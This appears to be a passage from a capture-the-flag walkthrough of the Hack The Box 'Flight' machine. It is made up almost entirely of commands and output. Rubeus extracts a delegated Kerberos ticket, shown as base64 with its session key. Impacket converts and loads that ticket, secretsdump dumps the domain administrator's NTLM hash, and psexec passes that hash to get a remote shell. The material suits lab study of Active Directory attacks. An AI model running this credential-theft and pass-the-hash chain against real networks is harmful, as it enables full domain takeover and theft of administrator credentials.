```
.\rb.exe tgtdeleg /nowrap
```
```
PS C:\users\Public> .\rb.exe tgtdeleg /nowrap
.\rb.exe tgtdeleg /nowrap

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.1.2


[*] Action: Request Fake Delegation TGT (current user)

[*] No target SPN specified, attempting to build 'cifs/dc.domain.com'
[*] Initializing Kerberos GSS-API w/ fake delegation for target 'cifs/g0.flight.htb'
[+] Kerberos GSS-API initialization success!
[+] Delegation requset success! AP-REQ delegation ticket is now in GSS-API output.
[*] Found the AP-REQ delegation ticket in the GSS-API output.
[*] Authenticator etype: aes256_cts_hmac_sha1
[*] Extracted the service ticket session key from the ticket cache: rQgagG/o/XReH+UydjFGRggOT54qyhNldEDZEzxNZLM=
[+] Successfully decrypted the authenticator
[*] base64(ticket.kirbi):

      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

```


```
┌──(root㉿kali)-[/home/kali/Desktop/Extplorer-PG]
└─# file tgt_g0.kirbi
tgt_g0.kirbi: ASCII text, with very long lines (1824)
```

```
base64 -w0 -d < tgt_g0.kirbi > TGT_G0.kirbi
```
```
┌──(root㉿kali)-[/home/kali/Desktop/Extplorer-PG]
└─# file TGT_G0.kirbi
TGT_G0.kirbi: data
```
```
└─# ticketConverter.py TGT_G0.kirbi TGT_G0.ccache
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] converting kirbi to ccache...
[+] done

```

```
export KRB5CCNAME=TGT_G0.ccache
```
```
sudo systemctl stop systemd-timesyncd
sudo systemctl disable systemd-timesyncd
```
```
sudo ntpdate -s flight.htb
```
```
secretsdump.py -k -no-pass g0.flight.htb -just-dc-user administrator
```

```
 psexec.py ./Administrator@10.10.11.187 -hashes aad3b435b51404eeaad3b435b51404ee:43bbfc530bab76141b12c8446e30c17c
```